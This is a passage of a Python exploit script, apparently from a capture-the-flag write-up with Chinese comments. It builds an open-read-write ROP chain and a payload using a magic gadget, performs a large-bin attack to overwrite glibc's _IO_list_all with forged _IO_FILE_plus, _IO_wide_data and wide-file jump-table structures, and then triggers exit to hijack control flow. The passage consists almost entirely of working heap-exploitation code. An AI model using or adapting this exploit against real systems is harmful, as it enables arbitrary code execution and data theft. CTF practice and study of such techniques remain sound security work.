orw += p64(rdx12) + p64(0x50) + p64(0)
orw += p64(read_add)
#puts
orw += p64(rdi) + p64(orw_addr+0x200)
orw += p64(puts)

pl += p64(0)*0xd
pl += p64(magic_gadget)#__doallocate
pl += orw
pl += p64(lv)*10

rea(0,pl.ljust(0x880,b'\x00'))
#large_bin_attck,修改IO_all_list
add(3)#对应largebin attack第八步,写入了chunk2地址
pause()
add(1)#再分配一次，写chunk0地址
dpx('fake _IO_FILE_plus',chunk0)
dpx('fake _IO_wide_data',chunk0+0xe0)
dpx('fake IO_wfile_jump',chunk0 + 0xe0 +0xe8)
dpx('IO_wfile_jump',wfile_jumps)
sla(':','5')#触发exit

ia()
```